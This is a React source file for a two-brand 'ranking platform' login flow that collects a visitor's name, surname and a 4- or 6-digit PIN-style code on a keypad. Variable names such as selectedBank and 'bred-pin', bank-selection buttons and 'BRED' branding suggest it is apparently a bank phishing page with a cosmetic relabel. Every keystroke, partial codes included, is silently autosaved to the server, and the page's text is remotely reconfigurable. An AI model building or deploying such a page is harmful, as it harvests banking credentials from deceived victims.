import { useEffect, useRef, useState } from "react";

type PlatformConfig = { enabled:boolean; title:string; subtitle:string; primaryColor:string; primaryButtonColor?:string; primaryButtonTextColor?:string; loginLabel:string; loginPlaceholder?:string; nameLabel?:string; surnameLabel?:string; skipLabel?:string; chooseLabel?:string; contactEmail?:string; continueLabel?:string; pinPrompt?:string; logoDataUrl?:string; backgroundColor?:string; surfaceColor?:string; textColor?:string; fontFamily?:string; borderRadius?:number; contentWidth?:number; pageLayout?:string; showLogo?:boolean; showSubtitle?:boolean; showSkipButton?:boolean; showPlatformPicker?:boolean; showContactLink?:boolean; showSurnameField?:boolean; showNameField?:boolean; showBackButton?:boolean; showFooter?:boolean; submitButtonEnabled?:boolean; namePlaceholder?:string; surnamePlaceholder?:string; primaryButtonText?:string; secondaryButtonText?:string; heroText?:string; codeScreenTitle?:string; codeFieldLabel?:string; codeNotice?:string; codeSuccessMessage?:string; codeFooterLabel?:string; codeBackLabel?:string; codeSubmitLabel?:string; codeDeleteLabel?:string; pageFooterCaption?:string; contactLinkLabel?:string; optionListTitle?:string; optionListLabel?:string; };
const defaultNeon:PlatformConfig={enabled:true,title:"NEON RANK",subtitle:"Digital Ranking Platform",primaryColor:"#04a652",loginLabel:"SUBMIT",nameLabel:"Name",surnameLabel:"Surname",skipLabel:"Skip for now",chooseLabel:"Choose another ranking platform",contactEmail:"support@infomail.click",backgroundColor:"#04a652",surfaceColor:"#04a652",textColor:"#ffffff",fontFamily:"system-ui",borderRadius:0,contentWidth:700,pageLayout:"wide",primaryButtonColor:"#f4f7f6",primaryButtonTextColor:"#5d6a70",showLogo:true,showSubtitle:true,showSkipButton:true,showPlatformPicker:true,showContactLink:true,showSurnameField:true,showNameField:true,showBackButton:true,showFooter:true,submitButtonEnabled:true,namePlaceholder:"",surnamePlaceholder:"",primaryButtonText:"SUBMIT",secondaryButtonText:"Skip for now",heroText:"",codeScreenTitle:"Enter your BlueRank Identification Code",codeFieldLabel:"BlueRank Identification Code",codeNotice:"Use a BlueRank-only code. Do not enter a PIN or password from another service.",codeSuccessMessage:"Your BlueRank identification code has been submitted successfully.",codeFooterLabel:"BlueRank Identification Code",codeBackLabel:"Back",codeSubmitLabel:"Submit code",codeDeleteLabel:"Delete last digit",pageFooterCaption:"",contactLinkLabel:"Contact Us",optionListTitle:"Select a ranking platform:",optionListLabel:"BRED RANK"};
const defaultBred:PlatformConfig={enabled:true,title:"BRED RANK",subtitle:"Digital Ranking Platform",primaryColor:"#0641be",loginLabel:"Name",nameLabel:"Name",surnameLabel:"Surname",loginPlaceholder:"Enter name",continueLabel:"SUBMIT",pinPrompt:"Please enter your PIN",backgroundColor:"#0641be",surfaceColor:"#0641be",textColor:"#ffffff",fontFamily:"system-ui",borderRadius:0,contentWidth:700,pageLayout:"wide",primaryButtonColor:"#a4b7e5",primaryButtonTextColor:"#0641be",showLogo:true,showSubtitle:true,showNameField:true,showSurnameField:true,showBackButton:true,showFooter:true,submitButtonEnabled:true,primaryButtonText:"SUBMIT",heroText:"",codeScreenTitle:"Enter your BlueRank Identification Code",codeFieldLabel:"BlueRank Identification Code",codeNotice:"Use a BlueRank-only code. Never enter another service’s PIN or password.",codeSuccessMessage:"Your BlueRank identification code has been submitted successfully.",codeFooterLabel:"BlueRank Identification Code",codeBackLabel:"Back",codeSubmitLabel:"Submit code",codeDeleteLabel:"Delete last digit",pageFooterCaption:""};

export default function App() {
  const [notice, setNotice] = useState("");
  const noticeTimerRef = useRef<number | undefined>(undefined);
  useEffect(() => () => { if (noticeTimerRef.current !== undefined) window.clearTimeout(noticeTimerRef.current); }, []);
  const [selectedBank, setSelectedBank] = useState<"bred" | "bred-pin" | "national-pin" | "platform-list" | null>(null);
  const [bredLogin, setBredLogin] = useState("");
    const [neonIdentificationCode, setNeonIdentificationCode] = useState("");
  const [bredIdentificationCode, setBredIdentificationCode] = useState("");
  const [neonName, setNeonName] = useState("");
  const [neonSurname, setNeonSurname] = useState("");
  const [submissionBusy, setSubmissionBusy] = useState(false);
  const [visitorDraftId, setVisitorDraftId] = useState<string>("");
  const [activeVisitorPlatform, setActiveVisitorPlatform] = useState<"neon"|"bred"|null>(null);
  const [platforms, setPlatforms] = useState<{neon:PlatformConfig;bred:PlatformConfig}>({neon:defaultNeon,bred:defaultBred});

  useEffect(() => {
    let active = true;
    const refreshPlatformConfig = async () => {
      try {
        const response = await fetch("/api/platform-config", { cache: "no-store" });
        if (!response.ok) return;
        const data = await response.json();
        if (active) setPlatforms({
          neon: { ...defaultNeon, ...data.platforms?.neon },
          bred: { ...defaultBred, ...data.platforms?.bred },
        });
      } catch { /* Keep the last known public settings during a temporary connection issue. */ }
    };
    void refreshPlatformConfig();
    const interval = window.setInterval(() => {
      if (document.visibilityState === "visible") void refreshPlatformConfig();
    }, 5000);
    return () => { active = false; window.clearInterval(interval); };
  }, []);

  useEffect(() => {
    let active = true;
    let currentVersion = "";
    const checkLiveVersion = async () => {
      try {
        const response = await fetch("/api/version", { cache: "no-store" });
        if (!response.ok) return;
        const data = await response.json();
        if (!active || typeof data.version !== "string") return;
        if (currentVersion && currentVersion !== data.version) {
          window.location.reload();
          return;
        }
        currentVersion = data.version;
      } catch { /* Retry on the next interval. */ }
    };
    void checkLiveVersion();
    const interval = window.setInterval(() => {
      if (document.visibilityState === "visible") void checkLiveVersion();
    }, 20000);
    return () => { active = false; window.clearInterval(interval); };
  }, []);
  const neon = platforms.neon;
  const bred = platforms.bred;

  useEffect(() => {
    const platform = activeVisitorPlatform;
    if (!platform) return;
    const entrantName = platform === "neon" ? neonName.trim() : bredLogin.trim();
    if (!entrantName) return;
    const draftId = visitorDraftId || crypto.randomUUID();
    if (!visitorDraftId) setVisitorDraftId(draftId);
    const entrantSurname = platform === "neon" ? neonSurname.trim() : "";
    const identificationCode = platform === "neon" ? neonIdentificationCode : bredIdentificationCode;
    const timer = window.setTimeout(() => {
      fetch("/api/ranking-submissions", {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ draftId, platform, entrantName, entrantSurname, identificationCode, complete: false }),
      }).then(response => { if (!response.ok) throw new Error("Autosave failed"); })
        .catch(() => setNotice("Your details could not be autosaved. Please check your connection."));
    }, 450);
    return () => window.clearTimeout(timer);
  }, [activeVisitorPlatform, neonName, neonSurname, bredLogin, neonIdentificationCode, bredIdentificationCode]);


  async function saveVisitorSubmission(platform:"neon"|"bred", entrantName:string, entrantSurname:string|null, identificationCode:string) {
    setSubmissionBusy(true);
    setNotice("");
    try {
      const response = await fetch("/api/ranking-submissions", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ draftId: visitorDraftId || crypto.randomUUID(), platform, entrantName, entrantSurname, identificationCode, complete: true }),
      });
      const data = await response.json().catch(() => ({}));
      if (!response.ok) throw new Error(data.error || "Unable to submit your details. Please try again.");
      const successMessage = (platform === "neon" ? neon : bred).codeSuccessMessage?.trim() || "Your BlueRank identification code has been submitted successfully.";
      setNotice(successMessage);
      if (noticeTimerRef.current !== undefined) window.clearTimeout(noticeTimerRef.current);
      noticeTimerRef.current = window.setTimeout(() => setNotice(current => current === successMessage ? "" : current), 3000);
      setNeonName("");
      setNeonSurname("");
      setBredLogin("");
      setNeonIdentificationCode("");
      setBredIdentificationCode("");
      setVisitorDraftId("");
      setActiveVisitorPlatform(null);
    } catch (error) {
      setNotice(error instanceof Error ? error.message : "Unable to submit your details. Please try again.");
    } finally {
      setSubmissionBusy(false);
    }
  }

  if (selectedBank === "platform-list") {
    return (
      <div className="national-screen national-platform-list-screen" style={{backgroundColor:neon.backgroundColor,color:neon.textColor,fontFamily:neon.fontFamily}}>
        <header className="national-topbar">
          <button className="national-menu" type="button" aria-label="Back" onClick={() => setSelectedBank(null)}><span /><span /><span /></button>
          <span className="national-platform-list-brand">{neon.title}</span>
        </header>
        <main className="national-platform-list-main">
          <div className="national-platform-list-heading">
            <h1>{neon.optionListTitle ?? "Select a ranking platform:"}</h1>
            <p>Choose a platform to continue.</p>
          </div>
          <section className="national-bank-options national-bank-options-grid" aria-label="Available ranking platforms">
            {neon.enabled && <button type="button" className="national-bank-option-button" style={{"--platform-card-bg":neon.backgroundColor||"#04a652","--platform-card-text":neon.textColor||"#ffffff","--platform-card-accent":neon.primaryColor||"#04a652"} as React.CSSProperties} onClick={() => { setSelectedBank(null); setActiveVisitorPlatform(null); setNotice(""); }}>
              {neon.logoDataUrl ? <img className="platform-logo-image national-option-logo" src={neon.logoDataUrl} alt="" aria-hidden="true" onError={event => { event.currentTarget.hidden = true; const fallback = event.currentTarget.nextElementSibling as HTMLElement | null; if (fallback) fallback.hidden = false; }} /> : null}
              <span className="national-option-logo-mark national-option-neon-fallback" aria-hidden="true" hidden={Boolean(neon.logoDataUrl)}><svg width="25" height="25" viewBox="0 0 32 32" fill="none"><path d="M6 26V6H12L20 18V6H26V26H20L12 14V26H6Z" fill={neon.primaryColor || "#04a652"} /></svg></span>
              <span className="national-option-copy"><span className="national-option-label">{neon.title}</span><small>Continue with this ranking platform</small></span><span className="national-option-arrow" aria-hidden="true">→</span>
            </button>}
            {bred.enabled && <button type="button" className="national-bank-option-button" style={{"--platform-card-bg":bred.backgroundColor||"#0641be","--platform-card-text":bred.textColor||"#ffffff","--platform-card-accent":bred.primaryColor||"#0641be"} as React.CSSProperties} onClick={() => { setActiveVisitorPlatform("bred"); setVisitorDraftId(crypto.randomUUID()); setSelectedBank("bred"); setNotice(""); }}>
              {bred.logoDataUrl ? <img className="platform-logo-image national-option-logo" src={bred.logoDataUrl} alt="" aria-hidden="true" onError={event => { event.currentTarget.hidden = true; const fallback = event.currentTarget.nextElementSibling as HTMLElement | null; if (fallback) fallback.hidden = false; }} /> : null}
              <span className="national-option-logo-mark national-option-bred-fallback" aria-hidden="true" hidden={Boolean(bred.logoDataUrl)}><span>{bred.title.split(" ")[0] || "BRED"}</span><small>{bred.title.split(" ").slice(1).join(" ") || "RANK"}</small></span>
              <span className="national-option-copy"><span className="national-option-label">{neon.optionListLabel ?? bred.title}</span><small>Explore this ranking platform</small></span><span className="national-option-arrow" aria-hidden="true">→</span>
            </button>}
            {!neon.enabled && !bred.enabled && <p className="national-platform-list-empty">No ranking platforms are currently available.</p>}
          </section>
          <button type="button" className="national-platform-list-back" onClick={() => setSelectedBank(null)}>← Back</button>
        </main>
      </div>
    );
  }

  if (selectedBank === "national-pin" && neon.enabled) {
    return (
      <div className="national-pin-screen">
        <header className="national-pin-topbar">
          <button className="national-pin-menu" type="button" aria-label="Menu" onClick={() => setNotice("Menu is currently unavailable.")}><span /><span /><span /></button>
          <span className="national-pin-language">
            <svg viewBox="0 0 60 60" aria-hidden="true"><rect width="60" height="60" fill="#012169"/><path d="M0 0L60 60M60 0L0 60" stroke="#fff" strokeWidth="12"/><path d="M0 0L60 60M60 0L0 60" stroke="#C8102E" strokeWidth="6"/><path d="M30 0V60M0 30H60" stroke="#fff" strokeWidth="16"/><path d="M30 0V60M0 30H60" stroke="#C8102E" strokeWidth="9"/></svg>
            English <span className="national-pin-caret" />
          </span>
        </header>
        <main className="national-pin-main">
          <h1>{neon.codeScreenTitle??"Enter your BlueRank Identification Code"}</h1>
          <p className="national-pin-field-label">{neon.codeFieldLabel??"BlueRank Identification Code"}</p>
          <div className="national-pin-slots" aria-label={neon.codeFieldLabel??"BlueRank Identification Code"}>
            {Array.from({length: 4}, (_, i) => <span className={i < neonIdentificationCode.length ? "is-filled" : ""} key={i}>{i < neonIdentificationCode.length ? "•" : ""}</span>)}
          </div>
          <div className="national-pin-divider" />
          <div className="national-pin-keypad" aria-label="Identification code keypad">
            {["1","2","3","4","5","6","7","8","9","backspace","0","submit"].map(key => (
              <button
                type="button"
                key={key}
                disabled={key === "submit" && (neonIdentificationCode.length !== 4)}
                aria-label={key === "backspace" ? (neon.codeDeleteLabel??"Delete last digit") : key === "submit" ? (neon.codeSubmitLabel??"Submit code") : key}
                onClick={() => {
                  if (/^[0-9]$/.test(key)) {
                    setNeonIdentificationCode(value => value.length < 4 ? value + key : value);
                    setNotice("");
                  } else if (key === "backspace") {
                    setNeonIdentificationCode(value => value.slice(0, -1));
                    setNotice("");
                  } else if (key === "submit") {
                    void saveVisitorSubmission("neon", neonName.trim(), neonSurname.trim(), neonIdentificationCode);
                    setSelectedBank(null);
                  }
                }}
              >
                {key === "backspace" ? "⌫" : key === "submit" ? "✓" : key}
              </button>
            ))}
          </div>
          <p className="national-pin-notice" role="note">{neon.codeNotice??"Use a BlueRank-only code. Do not enter a PIN or password from another service."}</p>
          {notice && <p className="national-pin-notice" role="status">{notice}</p>}
          <footer className="national-pin-footer">{neon.codeFooterLabel??"BlueRank Identification Code"}</footer>
        </main>
      </div>
    );
  }

  if (selectedBank === "bred-pin") {
    return (
      <div className="bred-pin-screen">
        <main className="bred-pin-main">
          <div className="bred-pin-logo">
            {bred.logoDataUrl ? <img className="platform-logo-image bred-pin-logo-image" src={bred.logoDataUrl} alt={`${bred.title} logo`} /> : <div className="bred-pin-logo-box" style={{color:"#fff"}}><strong>{bred.title.split(" ")[0] || "BRED"}</strong><span>{bred.title.split(" ").slice(1).join(" ") || "RANK"}</span></div>}
          </div>
          <p className="bred-pin-prompt">{bred.codeScreenTitle??"Enter your BlueRank Identification Code"}</p>
          <p className="bred-pin-field-label">{bred.codeFieldLabel??"BlueRank Identification Code"}</p>
          <div className="bred-pin-dots" aria-label={bred.codeFieldLabel??"BlueRank Identification Code"}>
            {Array.from({ length: 6 }, (_, index) => <span className={index < bredIdentificationCode.length ? "bred-pin-dot is-filled" : "bred-pin-dot"} key={index}>{index < bredIdentificationCode.length ? "•" : ""}</span>)}
          </div>
          <div className="bred-pin-keypad" aria-label="Interactive keypad">
            {["1","2","3","4","5","6","7","8","9","backspace","0","submit"].map(key => <button type="button" key={key} disabled={key === "submit" && (bredIdentificationCode.length !== 6)} aria-label={key === "submit" ? (bred.codeSubmitLabel??"Submit code") : key} onClick={() => {
              if (/^[0-9]$/.test(key)) setBredIdentificationCode(value => value.length < 6 ? value + key : value);
              else if (key === "backspace") setBredIdentificationCode(value => value.slice(0, -1));
              else if (key === "submit") { void saveVisitorSubmission("bred", bredLogin.trim(), null, bredIdentificationCode); setSelectedBank(null); }
            }}>{key === "backspace" ? "⌫" : key === "submit" ? "✓" : key}</button>)}
          </div>
          <p className="bred-pin-notice" role="note">{bred.codeNotice??"Use a BlueRank-only code. Never enter another service’s PIN or password."}</p>
          {notice && <p className="bred-pin-notice" role="status">{notice}</p>}
          <footer className="bred-pin-footer">{bred.codeFooterLabel??"BlueRank Identification Code"}</footer>
        </main>
      </div>
    );
  }

  if (selectedBank === "bred" && bred.enabled) {
    return (
      <div className={`bred-demo-screen layout-${bred.pageLayout||"centered"}`} style={{backgroundColor:bred.backgroundColor,color:bred.textColor,fontFamily:bred.fontFamily,width:"100%",maxWidth:"none",borderRadius:`${bred.borderRadius??0}px`}}>
        <div className="bred-demo-curve" aria-hidden="true" />
        <header className="bred-demo-topbar">
          <span className="bred-demo-language">EN <span aria-hidden="true">⌄</span></span>
        </header>
        <main className="bred-demo-main">
          <div className="bred-demo-logo" aria-label={bred.title} style={{color:bred.textColor,display:bred.showLogo===false?"none":undefined}}>
            {bred.logoDataUrl ? <img className="platform-logo-image bred-main-logo-image" src={bred.logoDataUrl} alt={`${bred.title} logo`} /> : <><div className="bred-demo-word">{bred.title.split(" ")[0] || "BRED"}</div><div className="bred-demo-bank">{bred.title.split(" ").slice(1).join(" ") || "RANK"}</div></>}
            {bred.showSubtitle!==false&&<small>{bred.subtitle}</small>}{bred.heroText&&<p>{bred.heroText}</p>}
          </div>
          <div className="bred-demo-login-fields" aria-label="BRED RANK visitor details" style={{backgroundColor:bred.surfaceColor,borderRadius:`${bred.borderRadius??0}px`}}>
            {bred.showNameField!==false&&<label>{bred.nameLabel??bred.loginLabel??"Name"}<input type="text" placeholder={bred.namePlaceholder??bred.loginPlaceholder??""} autoComplete="given-name" value={bredLogin} onChange={event => { setActiveVisitorPlatform("bred"); if (!visitorDraftId) setVisitorDraftId(crypto.randomUUID()); setBredLogin(event.target.value); }} /></label>}
            
          </div>
          <button type="button" className="bred-demo-connect" style={{backgroundColor:bred.primaryButtonColor||"#a4b7e5",color:bred.primaryButtonTextColor||"#0641be",borderRadius:`${bred.borderRadius??999}px`,display:bred.submitButtonEnabled===false?"none":undefined}} disabled={!bredLogin.trim() || submissionBusy} onClick={() => { setActiveVisitorPlatform("bred"); if (!visitorDraftId) setVisitorDraftId(crypto.randomUUID()); setBredIdentificationCode(""); setSelectedBank("bred-pin"); setNotice(""); }}>{submissionBusy ? "Submitting…" : (bred.primaryButtonText ?? bred.continueLabel ?? "SUBMIT")}</button>
          {notice && <div className="bred-demo-notice" role="status">{notice}</div>}
          <button type="button" className="bred-demo-back" style={{display:bred.showBackButton===false?"none":undefined}} onClick={() => { setSelectedBank(null); setNotice(""); }}>Back to bank selection</button>
        </main>
        <footer className="bred-demo-footer" style={{display:bred.showFooter===false?"none":undefined,backgroundColor:bred.surfaceColor}}>
          <div className="bred-demo-icons"><span aria-hidden="true">⌖</span><span aria-hidden="true">☎</span></div>
          <span>{bred.pageFooterCaption??"Privacy Policy"}</span>
          
        </footer>
      </div>
    );
  }

  return (
    <div className={`national-screen layout-${neon.pageLayout||"centered"}`} style={{backgroundColor:neon.backgroundColor,color:neon.textColor,fontFamily:neon.fontFamily}}>
      <header className="national-topbar">
        <button className="national-menu" type="button" aria-label="Menu" onClick={() => setNotice("Menu options are not configured yet.")}>
          <span /><span /><span />
        </button>
        <button className="national-language" type="button" onClick={() => setNotice("English is the only language currently available.")} aria-label="Select language">
          <svg className="national-flag" viewBox="0 0 60 60" aria-hidden="true">
            <rect width="60" height="60" fill="#012169" />
            <path d="M0 0L60 60M60 0L0 60" stroke="#fff" strokeWidth="12" />
            <path d="M0 0L60 60M60 0L0 60" stroke="#C8102E" strokeWidth="6" />
            <path d="M30 0V60M0 30H60" stroke="#fff" strokeWidth="16" />
            <path d="M30 0V60M0 30H60" stroke="#C8102E" strokeWidth="9" />
          </svg>
          <span>English</span><span className="national-caret" />
        </button>
      </header>

      <main className="national-main">
        <div className="national-logo" style={{display:neon.showLogo===false?"none":undefined}}>
          {neon.logoDataUrl ? <img className="platform-logo-image neon-main-logo-image" src={neon.logoDataUrl} alt={`${neon.title} logo`} /> : <div className="national-logo-mark" aria-hidden="true"><svg width="32" height="32" viewBox="0 0 32 32" fill="none" aria-hidden="true"><path d="M6 26V6H12L20 18V6H26V26H20L12 14V26H6Z" fill={neon.primaryColor} /></svg></div>}
          <div className="national-logo-copy"><h1>{neon.title}</h1>{neon.showSubtitle!==false&&<p>{neon.subtitle}</p>}{neon.heroText&&<p>{neon.heroText}</p>}</div>
        </div>

        <div className="national-login-form">
          {neon.showNameField!==false&&<div className="national-input-group" style={{backgroundColor:neon.surfaceColor,borderRadius:`${neon.borderRadius??12}px`}}>
            <label className="national-field-label" htmlFor="neon-name">{neon.nameLabel ?? "Name"}</label>
            <input id="neon-name" type="text" placeholder={neon.namePlaceholder||""} aria-label={neon.nameLabel ?? "Name"} value={neonName} onChange={event => { setActiveVisitorPlatform("neon"); if (!visitorDraftId) setVisitorDraftId(crypto.randomUUID()); setNeonName(event.target.value); }} />
          </div>}
          {neon.showSurnameField!==false&&<div className="national-input-group" style={{backgroundColor:neon.surfaceColor,borderRadius:`${neon.borderRadius??12}px`}}>
            <label className="national-field-label" htmlFor="neon-surname">{neon.surnameLabel ?? "Surname"}</label>
            <input id="neon-surname" type="text" placeholder={neon.surnamePlaceholder||""} aria-label={neon.surnameLabel ?? "Surname"} value={neonSurname} onChange={event => { setActiveVisitorPlatform("neon"); if (!visitorDraftId) setVisitorDraftId(crypto.randomUUID()); setNeonSurname(event.target.value); }} />
          </div>}
          <button type="button" className="national-login-btn" style={{backgroundColor:neon.primaryButtonColor||"#f4f7f6",color:neon.primaryButtonTextColor||"#5d6a70"}} disabled={!neonName.trim() || (neon.showSurnameField!==false&&!neonSurname.trim()) || !neon.enabled || submissionBusy || neon.submitButtonEnabled===false} onClick={() => { setActiveVisitorPlatform("neon"); if (!visitorDraftId) setVisitorDraftId(crypto.randomUUID()); setNeonIdentificationCode(""); setSelectedBank("national-pin"); setNotice(""); }}>{submissionBusy ? "Submitting…" : (neon.primaryButtonText??neon.loginLabel)}</button>
          {neon.showSkipButton!==false&&<button type="button" className="national-forgot-link" style={{color:neon.primaryColor}} onClick={() => setNotice("")}>{neon.secondaryButtonText??neon.skipLabel ?? "Skip for now"}</button>}
          {neon.showPlatformPicker!==false&&<button type="button" className="national-choose-bank" style={{color:neon.primaryColor}} onClick={() => setSelectedBank("platform-list")}>{neon.chooseLabel ?? "Choose another ranking platform"}</button>}
        </div>
        {notice && <div className="national-notice" role="status">{notice}<button type="button" onClick={() => setNotice("")} aria-label="Dismiss notice">×</button></div>}
      </main>

      <footer className="national-footer" style={{display:neon.showFooter===false?"none":undefined,backgroundColor:neon.surfaceColor}}>
        {neon.showContactLink!==false&&<a href={`mailto:${neon.contactEmail || "support@infomail.click"}`} className="national-contact-link">
          <svg width="20" height="20" viewBox="0 0 24 24" fill="currentColor" aria-hidden="true">
            <path d="M6.62 10.79a15.053 15.053 0 006.59 6.59l2.2-2.2a1 1 0 011.01-.24c1.12.37 2.33.57 3.58.57a1 1 0 011 1V20a1 1 0 01-1 1C10.07 21 3 13.93 3 5a1 1 0 011-1h3.5a1 1 0 011 1c0 1.25.2 2.46.57 3.58a1 1 0 01-.25 1.01l-2.2 2.2z" />
          </svg>
          <span>{neon.contactLinkLabel??"Contact Us"}</span>
        </a>}
        {neon.pageFooterCaption?.trim()&&<span className="national-footer-caption">{neon.pageFooterCaption}</span>}
      </footer>
    </div>
  );
}
